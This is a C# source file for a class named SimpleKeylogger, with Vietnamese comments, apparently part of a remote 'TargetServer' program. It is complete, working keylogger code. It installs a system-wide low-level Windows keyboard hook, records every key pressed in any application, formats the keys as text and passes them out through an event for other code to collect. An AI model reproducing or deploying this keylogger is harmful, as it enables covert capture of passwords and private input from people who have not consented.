using System;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Text;
using System.Windows.Forms;

namespace TargetServer.Services
{
    public static class SimpleKeylogger
    {
        // ==========================================
        // 1. KHAI BÁO CÁC HÀM API WINDOWS (USER32.DLL)
        // ==========================================
        private const int WH_KEYBOARD_LL = 13;
        private const int WM_KEYDOWN = 0x0100;
        private static LowLevelKeyboardProc _proc = HookCallback;
        private static IntPtr _hookID = IntPtr.Zero;

        // Sự kiện gửi phím về Form
        public static event Action<string> OnKeyPressed;

        // Import hàm cài đặt Hook
        [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

        // Import hàm gỡ bỏ Hook (QUAN TRỌNG ĐỂ KHÔNG MẤT DRIVER)
        [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern bool UnhookWindowsHookEx(IntPtr hhk);

        // Import hàm chuyển tiếp lệnh
        [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

        // Import hàm lấy Module
        [DllImport("kernel32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        private static extern IntPtr GetModuleHandle(string lpModuleName);

        private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

        // ==========================================
        // 2. HÀM BẮT ĐẦU GHI (START)
        // ==========================================
        public static void Start()
        {
            // Nếu chưa hook thì mới hook
            if (_hookID == IntPtr.Zero)
            {
                _hookID = SetHook(_proc);
            }
        }

        // ==========================================
        // 3. HÀM DỪNG GHI (STOP) - KHẮC PHỤC LỖI TOUCHPAD
        // ==========================================
        public static void Stop()
        {
            // Nếu đang hook thì gỡ ra trả lại cho Windows
            if (_hookID != IntPtr.Zero)
            {
                UnhookWindowsHookEx(_hookID);
                _hookID = IntPtr.Zero;
            }
        }

        // ==========================================
        // 4. LOGIC XỬ LÝ HOOK
        // ==========================================
        private static IntPtr SetHook(LowLevelKeyboardProc proc)
        {
            using (Process curProcess = Process.GetCurrentProcess())
            using (ProcessModule curModule = curProcess.MainModule)
            {
                return SetWindowsHookEx(WH_KEYBOARD_LL, proc, GetModuleHandle(curModule.ModuleName), 0);
            }
        }

        private static IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
        {
            if (nCode >= 0 && wParam == (IntPtr)WM_KEYDOWN)
            {
                int vkCode = Marshal.ReadInt32(lParam);
                
                // Chuyển mã phím sang ký tự
                string keyChar = ((Keys)vkCode).ToString();

                // Xử lý các phím đặc biệt cho đẹp
                if (vkCode == 13) keyChar = "[Enter]";
                else if (vkCode == 32) keyChar = "[Space]";
                else if (vkCode == 8) keyChar = "[Back]";
                else if (vkCode == 9) keyChar = "[Tab]";
                else if (keyChar.Length > 1) keyChar = "[" + keyChar + "]";

                // Gửi sự kiện ra ngoài
                if (OnKeyPressed != null)
                {
                    OnKeyPressed(keyChar);
                }
            }
            
            // Chuyền lệnh tiếp cho hệ điều hành (để phím vẫn hoạt động)
            return CallNextHookEx(_hookID, nCode, wParam, lParam);
        }
    }
}